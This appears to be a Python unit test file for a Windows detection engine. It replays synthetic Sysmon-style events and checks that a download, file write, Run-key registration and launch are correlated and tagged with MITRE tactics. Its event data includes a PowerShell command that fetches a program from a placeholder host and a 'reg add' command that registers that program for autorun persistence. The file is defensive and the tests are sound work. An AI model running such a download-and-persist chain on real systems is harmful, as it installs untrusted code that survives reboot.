"""Local defensive replay of a recorded Run value and independent process/file evidence."""

import copy
import unittest

if __package__ == "scripts":
    from .test_windows_sigma import record
    from .test_windows_script_launch import POWERSHELL, guid
else:
    from test_windows_sigma import record
    from test_windows_script_launch import POWERSHELL, guid
from oxmole.detection import collect


REG = r"C:\Windows\System32\reg.exe"
CMD = r"C:\Windows\System32\cmd.exe"
RUN = r"HKLM\Software\Microsoft\Windows\CurrentVersion\Run"
TARGET = r"C:\Windows\support-tool.exe"
DATA = "support-tool.exe"
REG_OP = 'reg add ' + RUN + ' /v "Local Support" /t REG_SZ /d "' + DATA + '" /f'


def events():
    common = {"User":r"LAB\operator"}
    download = dict(common, Image=POWERSHELL, ProcessGuid=guid(1), ProcessId="41",
                    CommandLine='powershell -Command "Invoke-WebRequest \'https://cdn.example.invalid/support\' -OutFile \'' + TARGET + '\'\"')
    write = {"Image":POWERSHELL, "ProcessGuid":guid(1), "ProcessId":"41", "TargetFilename":TARGET}
    shell = dict(common, Image=CMD, ProcessGuid=guid(2), ProcessId="42", CommandLine='cmd /c "' + REG_OP + '"')
    register = dict(common, Image=REG, ProcessGuid=guid(3), ProcessId="43", CommandLine=REG_OP,
                    ParentImage=CMD, ParentProcessGuid=guid(2), ParentProcessId="42")
    value = {"Image":REG, "ProcessGuid":guid(3), "ProcessId":"43", "EventType":"SetValue",
             "TargetObject":RUN+r"\Local Support", "Details":DATA}
    launch = dict(common, Image=TARGET, ProcessGuid=guid(4), ProcessId="44",
                  CommandLine=TARGET, OriginalFileName="vendorbench.exe", Company="Example Vendor")
    return [(1,download),(11,write),(1,shell),(1,register),(13,value),(1,launch)]


def observed(entries, overrides=None):
    inputs=[]
    for original,(eid,fields) in enumerate(entries):
        raw=record(eid,fields)
        raw["raw_text"]=raw["raw_text"].replace("09:32:01Z",f"09:32:{original+1:02d}Z")
        if overrides and original in overrides:
            a,b=overrides[original]
            raw["raw_text"]=raw["raw_text"].replace(a,b)
        inputs.append((str(original),raw))
    return {row.ident:t for row in collect(reversed(inputs)) for t,_,why in row.corroborated_signals
            if why=="downloaded-program-written-registered-and-launched"}


class WindowsDownloadAutorunTests(unittest.TestCase):
    def test_target_identity_does_not_require_a_malicious_filename_or_embedded_publisher_name(self):
        self.assertEqual(observed(events()),{"0":"TA0011","1":"TA0011","2":"TA0003","3":"TA0003",
                                            "4":"TA0003","5":"TA0002"})

    def test_file_version_registry_process_and_launch_must_independently_agree(self):
        for index,fields in (
            (0, {"CommandLine":'powershell -Command "Write-Output \'Invoke-WebRequest\'"'}),
            (0, {"CommandLine":events()[0][1]["CommandLine"].replace("Invoke-WebRequest","'Invoke-WebRequest'")}),
            (0, {"User":"another-account"}), (1, {"ProcessGuid":guid(5)}), (1, {"ProcessId":"66"}),
            (1, {"TargetFilename":r"C:\Temp\support-tool.exe"}), (3, {"CommandLine":REG_OP.replace(" add ", " query ")}),
            (3, {"CommandLine":REG_OP.replace('"Local Support"','"Unrelated"')}),
            (4, {"EventType":"DeleteValue"}), (4, {"Details":"unrelated.exe"}), (4, {"ProcessGuid":guid(7)}),
            (5, {"OriginalFileName":DATA}), (5, {"OriginalFileName":"-"}), (5, {"User":"other"}),
            (5, {"Image":r"C:\Temp\support-tool.exe"})):
            with self.subTest(fields=fields):
                records=events()
                records[index][1].update(fields)
                self.assertEqual(observed(records),{})
        self.assertEqual(observed(events(),{4:("station.branch.local","station.other.local")}),{})
        self.assertEqual(observed(events(),{1:("09:32:02Z","09:35:02Z")}),{})
        self.assertEqual(observed(events(),{5:("09:32:06Z","15:32:06Z")}),{})
        for inserted in ((23,events()[1][1]),copy.deepcopy(events()[1])):
            with self.subTest(add=inserted[0]):
                dataset=events()
                dataset.insert(5,inserted)
                self.assertEqual(observed(dataset),{})

    def test_parent_only_marked_when_it_actually_invoked_the_same_reg_command(self):
        for replacement in ({"ProcessGuid":guid(8)},{"CommandLine":"cmd /c echo " + REG_OP},
                            {"CommandLine":'cmd /c "' + REG_OP.replace('"Local Support"','"Other"')+'"'}):
            records=events()
            records[2][1].update(replacement)
            result=observed(records)
            self.assertNotIn("2", result)
            self.assertEqual(len(result),5)

if __name__ == "__main__":
    unittest.main()
